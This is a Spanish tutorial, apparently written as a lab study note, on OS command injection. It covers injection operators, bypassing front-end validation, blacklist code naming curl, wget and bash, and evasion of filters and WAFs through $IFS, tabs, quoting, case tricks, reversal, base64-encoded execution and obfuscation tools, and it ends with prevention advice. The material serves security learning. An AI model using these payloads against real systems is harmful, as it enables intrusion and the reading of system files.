> Esta sección está basada en material de HTB Academy, reescrito y adaptado a mi entendimiento y estilo de documentación. Si quieres profundizar más, puedes visitar su página.

### Command Injection

**Command injection** es una de las vulnerabilidades más críticas en aplicaciones web. Permite a un atacante **ejecutar comandos del sistema operativo directamente en el servidor back-end**, lo que puede derivar en **compromiso total del sistema y, en escenarios más avanzados, compromiso de la red interna**.

Este tipo de vulnerabilidad típicamente conduce a **ejecución remota de código (RCE)**, escalada de privilegios, robo de información sensible y movimiento lateral dentro de la infraestructura.

---

**¿Qué es command injection?**

**Command injection** es una vulnerabilidad que ocurre cuando una aplicación **no valida ni filtra correctamente la entrada del usuario**, permitiendo que dicha entrada sea interpretada como **comandos del sistema operativo o código ejecutable**.

Esta vulnerabilidad forma parte del **OWASP Top 10**, específicamente bajo la categoría **A05: Injection**:
[https://owasp.org/Top10/2025/A05_2025-Injection/](https://owasp.org/Top10/2025/A05_2025-Injection/)

---

**Tipos más comunes de inyecciones**

|Inyección|Descripción|
|---|---|
|Inyección de comandos del sistema operativo|Ocurre cuando la entrada del usuario se usa directamente como parte de un comando del sistema operativo.|
|Inyección de código|Ocurre cuando la entrada del usuario es evaluada dinámicamente dentro de una función que ejecuta código.|
|Inyección SQL|Ocurre cuando la entrada del usuario se concatena directamente en una consulta SQL.|
|XSS / Inyección HTML|Ocurre cuando la entrada del usuario se muestra sin sanitización en una página web.|

Además, existen otros tipos de inyección como:
`LDAP Injection`, `NoSQL Injection`, `HTTP Header Injection`, `XPath Injection`, `IMAP Injection`, `ORM Injection`, entre otros.

---

## Detección de Command Injection

El proceso de detección de command injection es similar al utilizado para identificar otras vulnerabilidades de inyección. Consiste en **manipular la entrada del usuario** con distintos operadores y técnicas hasta observar **cambios en el comportamiento o en la salida de los comandos**.

En escenarios más avanzados, la detección puede requerir:

- **Fuzzing de parámetros**
- **Revisión de código fuente**
- **Análisis del comportamiento del servidor**
- **Pruebas de validación y sanitización de entrada**

---

### Escenario de Prueba

Al visitar la aplicación web mostrada en la siguiente imagen, observamos una utilidad llamada **Network Diagnostic Tool**, que solicita una dirección IP para verificar la conectividad de red.

La funcionalidad sugiere que el servidor ejecuta un comando de diagnóstico, probablemente `ping`, utilizando directamente la entrada proporcionada por el usuario.

---

**Prueba inicial**

Como primer paso, podemos ingresar la dirección IP local:

<img src="/budahacksecurity/uploads/md_images/iy/iy.png" style="max-width:100%; border-radius:8px;">

El resultado indica que el servidor ejecuta correctamente la prueba de conectividad, lo que nos permite inferir que el comando ejecutado en el backend es similar a:

```
ping -c 1 127.0.0.1
```

<img src="/budahacksecurity/uploads/md_images/iy/iy2.png" style="max-width:100%; border-radius:8px;">

Incluso sin acceso al código fuente, el comportamiento de la aplicación nos permite deducir cómo se construye el comando en el servidor.


## Métodos de Command Injection

Para inyectar comandos adicionales, podemos usar **operadores del sistema operativo** que permiten encadenar o ejecutar instrucciones adicionales.

| Operador      | Carácter   | URL Encoded    | Comportamiento                                                    |
| ------------- | ----------- | -------------- | ----------------------------------------------------------- |
| Punto y coma     | `;`         | `%3b`          | Ejecuta ambos comandos                                      |
| Nueva línea      | `\n`        | `%0a`          | Ejecuta ambos comandos                                      |
| Segundo plano    | `&`         | `%26`          | Ejecuta ambos (la segunda salida puede aparecer primero)          |
| Pipe          | \|          | %7c            | Ejecuta el primero, luego el segundo                         |
| AND lógico   | `&&`        | `%26%26`       | Ejecuta el segundo solo si el primero tiene éxito              |
| OR            | \|\|        | %7C%7C         | Ejecuta el segundo si el primero falla                      |
| Sub-shell     | `` `cmd` `` | `%60cmd%60`    | Ejecuta ambos (**Linux**)                                   |
| Sub-shell     | `$(cmd)`    | `%24%28cmd%29` | Ejecuta ambos (**Linux**)                                   |

Podemos ingresar un valor esperado (una IP) y luego añadir un comando adicional usando uno de los operadores anteriores:

```
ping 127.0.0.1 ; id
```

Si la aplicación **no valida ni sanitiza correctamente** la entrada, el servidor ejecutará ambos comandos.

<img src="/budahacksecurity/uploads/md_images/iy/iy3.png" style="max-width:100%; border-radius:8px;">

Al observar que:

- El comando adicional se ejecuta
- La salida cambia respecto al comportamiento normal
- No existe sanitización en el backend

Podemos confirmar que la aplicación es **vulnerable a command injection del sistema operativo**.


---
En algunos escenarios podemos encontrar mecanismos de validación implementados únicamente del lado del **cliente**, por ejemplo mediante JavaScript o atributos HTML como `pattern`.

En nuestro laboratorio, el formulario solo permite ingresar direcciones IPv4 válidas, bloqueando cualquier valor que no coincida con la expresión regular configurada.

<img src="/budahacksecurity/uploads/md_images/iy/iy4.png" style="max-width:100%; border-radius:8px;">

Es importante entender que:

> La validación del front-end **NO es un mecanismo de seguridad**, es solo una ayuda de usabilidad.

El navegador puede impedir que el formulario se envíe, pero el servidor no depende de esa validación.

Un atacante puede:

- Interceptar la solicitud
- Modificar manualmente el parámetro
- Enviarla directamente al servidor


**Procedimiento de Bypass**

1. Ingresar una IP válida para que el formulario permita el envío.
2. Enviar la solicitud al **Repeater** de Burp Suite usando `Ctrl + R`.
3. Dentro del Repeater, modificar el parámetro `host`.

Ejemplo conceptual de la solicitud interceptada:

```
GET /ping?host=127.0.0.1 HTTP/1.1
```
Reemplazar el valor por uno manipulado.

Ejemplo con codificación URL:
```
127.0.0.1%20;%20id
```
<img src="/budahacksecurity/uploads/md_images/iy/iy5.png" style="max-width:100%; border-radius:8px;">

> Nota: `%20` y `+` representan un espacio codificado en URL.

Al reenviar la solicitud, el servidor procesa el nuevo valor ya que **no existe validación en el backend**.


---

También podríamos evadir la validación si el parámetro está directamente expuesto en la URL, como en este caso:

```
/ping?host=127.0.0.1
```

Cuando accedemos a la aplicación mediante el formulario, la validación de JavaScript se ejecuta antes de enviar la solicitud. Sin embargo, si el atacante modifica manualmente la URL en la barra de direcciones del navegador, la validación del lado del cliente ya no interviene, ya que solo se ejecuta durante el evento `onsubmit` del formulario.

Por ejemplo, si accedemos inicialmente a:

```
http://localhost:8000/ping?host=127.0.0.1
```
<img src="/budahacksecurity/uploads/md_images/iy/iy6.png" style="max-width:100%; border-radius:8px;">

El servidor procesará la solicitud normalmente. Sin embargo, si alteramos directamente el valor del parámetro `host` en la URL y enviamos la solicitud, el backend recibirá el nuevo valor sin aplicar ninguna validación adicional, siempre que no exista un control del lado del servidor.

Esto demuestra que la validación implementada únicamente en el front-end puede ser evadida simplemente manipulando la URL, sin necesidad de interactuar con el formulario. En consecuencia, cualquier aplicación que dependa exclusivamente de controles del lado del navegador queda expuesta a la manipulación directa de parámetros HTTP.

Desde una perspectiva de seguridad, este comportamiento confirma que el navegador no es un entorno confiable y que todas las validaciones críticas deben implementarse obligatoriamente en el servidor antes de ejecutar cualquier lógica sensible o comando del sistema.

---
## Operadores Lógicos

Un aspecto importante a considerar es que también podemos usar **operadores lógicos** para intentar command injection. Los operadores más comunes son **AND (`&&`)** y **OR (`||`)**.

Estos operadores permiten un **control condicional de ejecución** de los comandos inyectados, dependiendo del resultado del comando original.

---

**Operador AND (`&&`)**

El operador **AND (`&&`)** ejecuta el segundo comando **solo si el primero se ejecuta con éxito**.

Ejemplo en un escenario vulnerable:

```
ping -c 1 127.0.0.1 && whoami
```
En este caso:

- Si el comando `ping` se ejecuta correctamente
- El sistema procederá a ejecutar `whoami`

Como se muestra en la siguiente imagen, ambos comandos se ejecutan correctamente, confirmando la presencia de **command injection**.

<img src="/budahacksecurity/uploads/md_images/iy/iy7.png" style="max-width:100%; border-radius:8px;">


---

**Operador OR (`||`)**

El operador **OR (`||`)** ejecuta el segundo comando **solo si el primero falla**.

Ejemplo:

```
ping -c 1 127.0.0.1 || whoami
```

Este operador es útil cuando el comando original **falla deliberadamente**, permitiendo que el comando inyectado se ejecute como alternativa.

<img src="/budahacksecurity/uploads/md_images/iy/iy8.png" style="max-width:100%; border-radius:8px;">


---

**Operador Pipe (`|`)**

Aunque **no es un operador lógico**, el operador **pipe (`|`)** es especialmente relevante en escenarios de command injection, ya que permite **redirigir la salida de un comando como entrada de otro**.

Ejemplo:
```
ping -c 1 127.0.0.1 | whoami
```
Este operador es útil cuando:

- Solo se muestra la salida del segundo comando
- Se necesitan evadir validaciones simples
- Se necesitan encadenar comandos sin depender del estado de éxito del primero

Los operadores utilizados para explotar vulnerabilidades de inyección **no se limitan únicamente a command injection**. También pueden usarse en otros vectores de ataque como **SQL injection, LDAP, XSS, SSRF, XXE**, entre otros.

A continuación se presenta una lista de **operadores de uso común**, teniendo en cuenta que su efectividad **depende del contexto, el lenguaje, el framework y el entorno del backend**.

**Operadores comunes por tipo de inyección**

| Tipo de Inyección                              | Operadores Comunes                                  |
| ------------------------------------------- | ------------------------------------------------- |
| SQL Injection                               | `'` `"` `;` `--` `/* */`                          |
| OS Command Injection                        | `;` `&&` `&` `\|`                                 |
| LDAP Injection                              | `*` `(` `)` `&` `\|`                              |
| XPath Injection                             | `'` `or` `and` `not` `substring` `concat` `count` |
| Code Injection                              | `'` `;` `--` `/* */` `$()` `${}` `#{}` `%{}` `^`  |
| Directory / Path Traversal                  | `../` `..\\` `%00`                                |
| Object Injection                            | `;` `&` `\|`                                      |
| XQuery Injection                            | `'` `;` `--` `/* */`                              |
| Shellcode Injection                         | `\x` `\u` `%u` `%n`                               |
| HTTP Header Injection                       | `\n` `\r\n` `\t` `%0d` `%0a` `%09`                |

Esta tabla **no es exhaustiva**. Existen múltiples variantes y combinaciones de operadores que pueden usarse dependiendo de:

- El sistema operativo
- El lenguaje de programación
- El framework web
- Cómo se procesa la entrada
- La presencia o ausencia de filtros y sanitización


---

## Identificación de Filtros

Como se demostró en múltiples escenarios, **mitigar únicamente del lado del cliente no es efectivo**, ya que este tipo de controles pueden ser **fácilmente evadidos** mediante la manipulación directa de la solicitud.

Por esta razón, las aplicaciones suelen implementar **controles adicionales en el backend**, como el uso de **listas negras de caracteres o palabras clave**, con el objetivo de detectar intentos de inyección y **bloquear la solicitud cuando se identifica un patrón sospechoso**.

**Filtros basados en listas negras**

Estos mecanismos buscan identificar la presencia de:

- Operadores (`;`, `&&`, `|`, `||`)
- Palabras clave (`cmd`, `exec`, `system`, `whoami`)
- Secuencias especiales (`../`, `$()`, `` ` ``)

Sin embargo, este enfoque tiene múltiples limitaciones, ya que las listas negras pueden ser **incompletas** y **susceptibles a evasión** mediante técnicas de ofuscación, codificación o concatenación de comandos.

**Web Application Firewalls (WAF)**

Una capa adicional de protección comúnmente usada es el **Web Application Firewall (WAF)**. Estos sistemas analizan las solicitudes HTTP y aplican reglas para **detectar y bloquear intentos de inyección**, incluyendo:

- Command injection
- SQL injection
- Cross-Site Scripting (XSS)
- Otros ataques a nivel de aplicación

Los WAF pueden ofrecer un **alcance más amplio** y mecanismos de detección avanzados, como firmas, heurísticas y análisis de comportamiento.

---
### Detección de WAF

Al intentar ingresar los operadores de inyección usados previamente (**`;`**, **`||`**, **`&&`**, **`|`**), la aplicación responde con un código de estado **HTTP 403 Forbidden**, indicando que la solicitud fue **bloqueada antes de llegar al backend**.

Este comportamiento es característico de la presencia de un **Web Application Firewall (WAF)**, que intercepta las solicitudes HTTP y aplica reglas de seguridad para detectar patrones asociados a intentos de inyección.


---

## Identificación de Listas Negras

En muchos escenarios, la aplicación **no indica explícitamente qué carácter u operador está siendo bloqueado**, dificultando identificar si la restricción se basa en **caracteres individuales**, **comandos del sistema** u **operadores lógicos**.

Esto suele deberse a la implementación de **múltiples listas negras en el backend**, cada una enfocada en un tipo específico de detección.

**Ejemplo de implementación en Python**

Un ejemplo común de este enfoque puede verse en el siguiente código:

```
BLACKLIST_CHARS = [";", "|", "&", "`", ">", "<", "\n", "\r"]

BLACKLIST_PATTERNS = [
    r"\bls\b",
    r"\bid\b",
    r"\bwhoami\b",
    r"\bpwd\b",
    r"\bcurl\b",
    r"\bwget\b",
    r"\bpython\b",
    r"\bperl\b",
    r"\bbash\b",
    r"\bsh\b"
]

BLACKLIST_LOGICAL = ["&&", "||"]
```
**Ejemplo de implementación en PHP**

```
<?php

$blacklist_chars = [
    ";",
    "|",
    "&",
    "`",
    ">",
    "<",
    "\n",
    "\r"
];

$blacklist_patterns = [
    "/\bls\b/i",
    "/\bid\b/i",
    "/\bwhoami\b/i",
    "/\bpwd\b/i",
    "/\bcurl\b/i",
    "/\bwget\b/i",
    "/\bpython\b/i",
    "/\bperl\b/i",
    "/\bbash\b/i",
    "/\bsh\b/i"
];

$blacklist_logical = [
    "&&",
    "||"
];

foreach ($blacklist_chars as $char) {
    if (strpos($input, $char) !== false) {
        die("Blocked by character blacklist");
    }
}

foreach ($blacklist_logical as $op) {
    if (strpos($input, $op) !== false) {
        die("Blocked by logical operator blacklist");
    }
}

foreach ($blacklist_patterns as $pattern) {
    if (preg_match($pattern, $input)) {
        die("Blocked by command blacklist");
    }
}
?>
```
En este ejemplo, se identifican **tres listas negras distintas**:

- **Lista negra de caracteres**, usada para bloquear símbolos peligrosos
- **Lista negra de comandos**, enfocada en palabras clave del sistema operativo
- **Lista negra de operadores lógicos**, usada para evitar la ejecución condicional de comandos

**Implicaciones prácticas**

Cuando **no se dispone de acceso al código fuente**, es necesario **probar diferentes caracteres, operadores y comandos** hasta identificar cuáles están siendo filtrados y cuáles no.

Este proceso normalmente se realiza:

- Manualmente (pruebas controladas)
- Automáticamente usando herramientas de **fuzzing**

Sin embargo, el uso de fuzzing debe manejarse con cuidado, ya que **genera un alto volumen de solicitudes en poco tiempo**, lo cual puede:

- Activar mecanismos de detección
- Causar bloqueos temporales
- Generar alertas en el WAF o el IDS


---

## Evadiendo Filtros de Espacios

Durante las pruebas, logramos identificar un carácter que permite evadir tanto el WAF como la lista negra implementada en el backend: **`\n` (salto de línea)**.

<img src="/budahacksecurity/uploads/md_images/iy/iy9.png" style="max-width:100%; border-radius:8px;">


Al intentar ejecutar un comando adicional, la aplicación responde nuevamente con un **bloqueo de solicitud (403 Forbidden)**.

Esto indica que, aunque logramos evadir el filtro usando el carácter de salto de línea (`\n`), el sistema sigue aplicando restricciones sobre otros elementos de la entrada.

Una posible causa es la existencia de una **lista negra específica para espacios**, bloqueando representaciones comunes como:

- Espacio normal: `" "`
- `+`
- `%20` (codificación URL del espacio)

Muchos filtros básicos detectan intentos de inyección cuando encuentran un patrón como:

```
127.0.0.1;   whoami
```

ya que el espacio separa el comando del argumento.

<img src="/budahacksecurity/uploads/md_images/iy/iy11.png" style="max-width:100%; border-radius:8px;">


## Usando el Carácter Tab como Bypass

Una técnica efectiva para evadir filtros que bloquean el carácter de espacio es usar el **tabulador horizontal**, representado como **%09**.

En muchos sistemas, tanto **Linux** como **Windows**, el tabulador se interpreta como un separador válido entre argumentos, igual que un espacio.

<img src="/budahacksecurity/uploads/md_images/iy/iy12.png" style="max-width:100%; border-radius:8px;">

Logramos evadir el filtro exitosamente.

**¿Por qué funciona?**

Si el filtro bloquea:

- `" "` (espacio)
- `+`
- `%20`

pero no contempla `%09`, entonces podemos reemplazar el espacio por un tabulador.

---

**Usando la Variable $IFS**

Otra técnica efectiva para evadir filtros que bloquean espacios es usar la variable de entorno de Linux **`$IFS`** (_Internal Field Separator_).

En sistemas Unix/Linux, `$IFS` define los caracteres que el intérprete de comandos usa como separadores de argumentos.
Por defecto, su valor incluye:

- Espacio
- Tabulador
- Salto de línea

Esto significa que puede usarse como sustituto de los espacios en los comandos.

<img src="/budahacksecurity/uploads/md_images/iy/iy13.png" style="max-width:100%; border-radius:8px;">


Observamos que la solicitud **no fue denegada** y logramos evadir nuevamente el filtro de espacios, confirmando que la técnica aplicada fue efectiva.

Esto demuestra que el mecanismo de filtrado implementado en la aplicación:

- No normaliza correctamente la entrada.
- No contempla variables de entorno como `$IFS`.
- Se basa en una lista negra incompleta.

---

**Múltiples Técnicas de Bypass**

Existen múltiples técnicas para evadir filtros que bloquean espacios. Algunas de ellas incluyen:

- Usar tabulador (`%09`)
- Usar salto de línea (`%0a`)
- Usar `$IFS`
- Concatenación de variables
- Expansión de parámetros
- Codificación parcial

Para explorar técnicas de bypass más avanzadas, puedes consultar el repositorio:

**[PayloadsAllTheThings](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Command%20Injection#bypass-without-space)**

Es una referencia ampliamente utilizada en el campo del pentesting y contiene ejemplos prácticos de bypass para distintos tipos de inyección.

---

# Evadiendo Filtros: Barra Diagonal `/` y Barra Invertida `\`

Un carácter comúnmente bloqueado en listas negras es la **barra diagonal (`/`)** y la **barra invertida (`\`)**, ya que son necesarias para especificar rutas en sistemas **Linux** y **Windows**.

Sin embargo, existen técnicas que permiten generar estos caracteres sin escribirlos directamente, evadiendo así el filtro.

---

**Linux**

En Linux existen varias técnicas para producir caracteres bloqueados usando **variables de entorno**, como hicimos previamente con `${IFS}`.

Aunque no existe una variable específica que contenga únicamente `/` o `;`, podemos extraer caracteres individuales de variables existentes usando **expansión de subcadenas**.

---

**Usando variables de entorno**

Por ejemplo, si imprimimos la variable `PATH`:

```
echo ${PATH}

/usr/local/bin:/usr/bin:/bin:/usr/games
```

Si tomamos el carácter en la posición `0` con longitud `1`:

```
echo ${PATH:0:1}

/
```

Obtenemos únicamente el carácter `/`.

---

**Otro ejemplo**

Podemos inspeccionar variables con:

```
printenv
```

Y luego extraer caracteres específicos. Por ejemplo:

```
echo ${LS_COLORS:10:1}

;
```

Esto permite generar caracteres bloqueados sin escribirlos directamente en el payload.

---

**Windows**

El mismo concepto funciona en Windows.

**CMD**

Podemos usar expansión de variables:

```
echo %HOMEPATH:~6,-11%

\
```

Explicación:

- `%HOMEPATH%` → `\Users\htb-student`
- `~6` → comienza desde la posición 6
- `-11` → elimina los últimos 11 caracteres
- Resultado → `\`

---

**PowerShell**

En PowerShell, las variables pueden tratarse como arreglos de caracteres:

```
$env:HOMEPATH[0]

\
```

También podemos listar todas las variables de entorno con:

```
Get-ChildItem Env:
```

Y seleccionar una que contenga el carácter que necesitamos.

---

**Desplazamiento de Caracteres**

Otra técnica consiste en generar caracteres mediante desplazamiento en la tabla ASCII.

En Linux, podemos usar `tr` para desplazar caracteres:

```
man ascii     # \ is 92, before it is [ which is 91
echo $(tr '!-}' '"-~'<<<[)

\
```

En este ejemplo:

- `[` (ASCII 91)
- Desplazado en +1
- Resultado → `\` (ASCII 92)

Esta técnica permite generar caracteres sin escribirlos explícitamente.

---

# Evadiendo Listas Negras de Comandos

Una **lista negra de comandos** consiste en un conjunto de palabras prohibidas (p. ej., `whoami`, `ls`, `id`, `pwd`, etc.).
Si el sistema detecta alguna de estas palabras en la solicitud, bloquea la ejecución.

Sin embargo, si logramos **ofuscar el comando** para que no coincida exactamente con la cadena filtrada, es posible evadir este tipo de protección.

---

Los filtros basados en listas negras suelen buscar coincidencias exactas de texto.

Si el filtro detecta:

whoami

Bloqueará la solicitud.
Pero si el shell interpreta correctamente el comando aunque el texto esté fragmentado, el filtro puede no detectarlo.

---

# Linux y Windows

Una técnica común consiste en **insertar caracteres que el shell ignora o interpreta sin alterar el resultado final**.

Tanto **Bash** en Linux como **PowerShell / CMD** en Windows pueden interpretar correctamente comandos que contienen comillas intercaladas.

Por ejemplo:

```
w'h'o'am'i
```
También funciona con comillas dobles:

```
w"h"o"am"i
```

<img src="/budahacksecurity/uploads/md_images/iy/iy14.png" style="max-width:100%; border-radius:8px;">


Observamos que al ingresar en la URL las técnicas usadas para evadir:

- Filtros de espacios
- Listas negras de comandos

La inyección se ejecutó exitosamente.

---

# Técnicas Específicas por Sistema Operativo


**Solo Linux**

En sistemas Linux (Bash), podemos insertar ciertos caracteres dentro del comando que no alteran su ejecución.

**Usando `$@`**

who$@mi

`$@` normalmente se expande a los argumentos del script.
Si no hay argumentos definidos, puede expandirse como una cadena vacía, permitiendo reconstruir el comando:

```
whoami
```

**Usando barra invertida `\`**

```
w\h\o\am\i
```

En Bash, la barra invertida actúa como carácter de escape.
El shell interpreta correctamente el comando, ignorando el efecto visual del escape intermedio.

Resultado final ejecutado:

```
whoami
```
---

**Solo Windows**

En Windows (CMD), el carácter `^` funciona como carácter de escape.

**Usando `^`**

```
who^ami
```

El intérprete de comandos ignora el `^` y ejecuta:

```
whoami
```
---

### Ofuscación Avanzada de Comandos

En algunos escenarios podemos enfrentar mecanismos de filtrado más robustos, como **WAFs (Web Application Firewalls)** o validaciones del lado del servidor mejor implementadas.

En estos casos, las técnicas básicas de evasión (como la manipulación de mayúsculas/minúsculas o espacios alternativos) pueden no ser suficientes.

Por lo tanto, es necesario aplicar técnicas de ofuscación más avanzadas que:

- Alteren la estructura visible del comando
- Fragmenten palabras clave
- Construyan comandos dinámicamente
- Usen expansiones del shell
- Eviten coincidencias directas con las listas negras

El objetivo es reducir la probabilidad de detección haciendo que el comando inyectado no coincida literalmente con las reglas del sistema de filtrado.

### Manipulación de Mayúsculas y Minúsculas

La manipulación de mayúsculas y minúsculas consiste en alterar el uso de mayúsculas y minúsculas dentro de un comando para evadir filtros basados en listas negras.

Ejemplos:

```
WHOAMI
WhOaMi
wHoAmI
```

---

**Windows**

En Windows (CMD / PowerShell), los comandos **no distinguen entre mayúsculas y minúsculas**, por lo que se ejecutan sin importar el formato:

```
WhOaMi
```

Funciona igual que:

```
whoami
```

---

**Linux**

Cuando trabajamos con Linux y un shell **bash**, que sí distingue entre mayúsculas y minúsculas, necesitamos ser más creativos.

Podemos usar un comando que transforme dinámicamente el texto antes de ejecutarlo.

Ejemplo:

```
$(tr "[A-Z]" "[a-z]"<<<"WhOaMi")

root
```

Al ejecutarlo en la terminal observamos que el comando se ejecuta correctamente, aunque la palabra proporcionada fue **WhOaMi**.

Este payload usa `tr` para reemplazar todos los caracteres en mayúscula por su equivalente en minúscula.

Al probarlo en la aplicación web vulnerable, el comando se ejecuta correctamente, permitiéndonos evadir filtros que solo bloquean la palabra exacta `whoami`.

<img src="/budahacksecurity/uploads/md_images/iy/iy15.png" style="max-width:100%; border-radius:8px;">


> ⚠ Nota: Este método funciona en **bash**, ya que utiliza la sintaxis `<<<` (here-string), que no es compatible con `/bin/sh`.


Podemos usar diferentes métodos en **bash** para transformar dinámicamente el comando y evadir filtros basados en coincidencias exactas.

|#|Técnica|Payload|Descripción|
|---|---|---|---|
|1|Expansión de parámetros|`$(a="WhOaMi"; printf %s "${a,,}")`|Convierte el contenido de la variable a minúsculas usando `${var,,}`.|
|2|Usando `tr`|`$(echo WhOaMi \| tr 'A-Z' 'a-z')`|Reemplaza mayúsculas por minúsculas antes de ejecutar.|
|3|Usando `awk`|`$(echo WhOaMi \| awk '{print tolower($0)}')`|Usa `tolower()` para transformar dinámicamente el texto.|
|4|Fragmentación y limpieza|`$(echo w h o a m i \| tr -d ' ')`|Reconstruye el comando eliminando los espacios intermedios.|
|5|Concatenación de variables|`$(a=who; b=ami; echo $a$b)`|Divide la palabra en partes para evitar la coincidencia directa.|
|6|Codificación hexadecimal|`$(printf "\x77\x68\x6f\x61\x6d\x69")`|Construye el comando usando valores ASCII en hexadecimal.|

---

**Comandos Invertidos**

Otra técnica de ofuscación consiste en **invertir el comando original** y luego reconstruirlo en tiempo de ejecución.

La idea es evitar escribir la palabra que está directamente bloqueada por la lista negra, de la siguiente manera:

Primer paso: en la terminal podemos invertirlo con `rev`:
```
echo "whoami" | rev

imaohw
```

Luego lo invertimos nuevamente usando un subshell `$()`:

```
$(rev<<<'imaohw')

root
```

Ahora que confirmamos que el payload funciona correctamente en la terminal, procedemos a probarlo en la aplicación web vulnerable para verificar si puede evadir la lista negra implementada.

Si el filtro solo bloquea la palabra exacta **whoami**, pero no detecta su versión invertida **imaohw**, el comando se reconstruirá en tiempo de ejecución y se ejecutará exitosamente en el servidor.

De esta manera verificamos si el mecanismo de filtrado es superficial y susceptible a técnicas de ofuscación dinámica.

<img src="/budahacksecurity/uploads/md_images/iy/iy16.png" style="max-width:100%; border-radius:8px;">


## **Comandos Invertidos en Windows**

La misma técnica puede aplicarse en entornos Windows usando **PowerShell**.

**Invirtiendo la cadena**

Podemos invertir una cadena usando índices negativos:

```
PS C:\> iex "$('imaohw'[-1..-20] -join '')"

imaohw
```

- `[-1..-20]` recorre la cadena en orden inverso
- `-join ''` une los caracteres sin espacios

**Reconstrucción y ejecución dinámica**

Ahora podemos ejecutar la cadena invertida usando un sub-shell con `iex` (Invoke-Expression):

```
PS C:\> iex "$('imaohw'[-1..-20] -join '')"

root
```

---

## **Comandos Codificados**

Esta técnica es útil cuando el comando contiene caracteres filtrados o caracteres que pueden ser modificados durante la decodificación de URL antes de llegar al shell.

En lugar de enviar el comando directamente, podemos **codificarlo** y luego **decodificarlo en tiempo de ejecución**.
Esto reduce la probabilidad de detección por parte de filtros o WAFs.

Cada payload puede ser único dependiendo de:

- Caracteres permitidos
- Tipo de filtro
- Nivel de validación del servidor

---

**Codificando el comando**

Ejemplo con `base64`:

```
echo -n 'cat /etc/passwd | grep 33' | base64
```

Salida:

```
Y2F0IC9ldGMvcGFzc3dkIHwgZ3JlcCAzMw==
```

---

**Decodificar y ejecutar en tiempo de ejecución**

Ahora decodificamos la cadena y la pasamos por pipe a bash para ejecución:

```
bash<<<$(base64 -d<<<Y2F0IC9ldGMvcGFzc3dkIHwgZ3JlcCAzMw==)
```

Esto provoca que:

1. `base64 -d` decodifique el contenido
2. `<<<` lo pase como entrada
3. `bash` ejecute el resultado

El comando original se reconstruye y se ejecuta dinámicamente.

<img src="/budahacksecurity/uploads/md_images/iy/iy17.png" style="max-width:100%; border-radius:8px;">


---

## **Herramientas de Evasión**

Al enfrentarnos a mecanismos de seguridad avanzados (WAF, validaciones robustas, EDR), las técnicas manuales pueden no ser suficientes.

En estos casos, se recomienda usar **herramientas de ofuscación automatizadas**, que generan payloads dinámicos y complejos.

---

**Linux – Bashfuscator**

**Bashfuscator** es una herramienta diseñada para ofuscar comandos de Bash automáticamente.

**Instalación básica:**

```
git clone https://github.com/Bashfuscator/Bashfuscator
cd Bashfuscator
pip3 install setuptools==65
python3 setup.py install --user
```

**Uso básico:**

```
./bashfuscator -c 'cat /etc/passwd'
```

La herramienta:

- Selecciona automáticamente las técnicas de ofuscación
- Puede generar payloads muy largos

Para generar un payload más corto:

```
./bashfuscator -c 'cat /etc/passwd' -s 1 -t 1 --no-mangling --layers 1
```

El resultado es un comando completamente ofuscado que ejecuta la misma instrucción original.

---

**Windows – DOSfuscation**

En Windows podemos usar **Invoke-DOSfuscation**, una herramienta interactiva para ofuscar comandos de CMD/PowerShell.

**Instalación:**

```
git clone https://github.com/danielbohannon/Invoke-DOSfuscation.git
Import-Module .\Invoke-DOSfuscation.psd1
Invoke-DOSfuscation
```

**Uso básico:**

```
SET COMMAND type C:\Users\htb-student\Desktop\flag.txt
encoding
```

La herramienta genera un comando altamente ofuscado usando variables de entorno y manipulación de cadenas.

---
# Previniendo Command Injection

Después de analizar cómo se explotan las command injection y cómo se evaden los filtros mediante ofuscación, es fundamental entender cómo prevenir esta vulnerabilidad en aplicaciones web. La defensa no debe basarse en simples listas negras, sino en un enfoque estructurado que combine desarrollo seguro y una configuración adecuada del servidor.

Siempre que sea posible, debe evitarse el uso de funciones que ejecuten comandos del sistema (`system`, `exec`, `shell_exec`, etc.), y en su lugar deben usarse funciones nativas del lenguaje. Por ejemplo, en PHP, para verificar conectividad sin usar `ping`, se puede usar lo siguiente:

```php
fsockopen($host, 80);
```

Si no existe alternativa y es estrictamente necesario ejecutar un comando del sistema, la entrada del usuario nunca debe concatenarse directamente. La entrada debe ser **validada y sanitizada en el back-end**, y el uso de este tipo de funciones debe mantenerse al mínimo.

La validación de entrada garantiza que los datos coincidan estrictamente con el formato esperado. Debe implementarse tanto en el front-end como en el back-end. En PHP, por ejemplo, una dirección IP puede validarse con:

```php
if (filter_var($_GET['ip'], FILTER_VALIDATE_IP)) {
    // execute function
} else {
    // deny request
}
```

En JavaScript o NodeJS, se puede usar una expresión regular estricta para validar el formato antes de procesarlo.

La validación por sí sola no es suficiente. Después de validar, debe realizarse una **sanitización de la entrada**, eliminando cualquier carácter especial innecesario. Por ejemplo, en PHP:

```php
$ip = preg_replace('/[^A-Za-z0-9.]/', '', $_GET['ip']);
```

En JavaScript:

```javascript
var ip = ip.replace(/[^A-Za-z0-9.]/g, '');
```

Este enfoque elimina caracteres que podrían usarse para inyección, como `;`, `|`, `&`, `$`, `(`, `)`, u otros operadores del shell. Las listas negras simples no son suficientes, ya que pueden evadirse mediante técnicas de ofuscación. El escapado de caracteres especiales tampoco es completamente seguro, ya que existen múltiples métodos para evadirlo.

Una prevención efectiva combina **buenas prácticas de codificación segura**, validación estricta, sanitización adecuada y pruebas de penetración constantes. Incluso un solo error en una aplicación grande puede introducir una vulnerabilidad crítica, por lo que la seguridad debe abordarse de manera integral y continua.


>  Para aplicar los conceptos de Command Injection explicados en este documento, puedes practicar en la máquina Internal disponible en la plataforma DockerLabs.
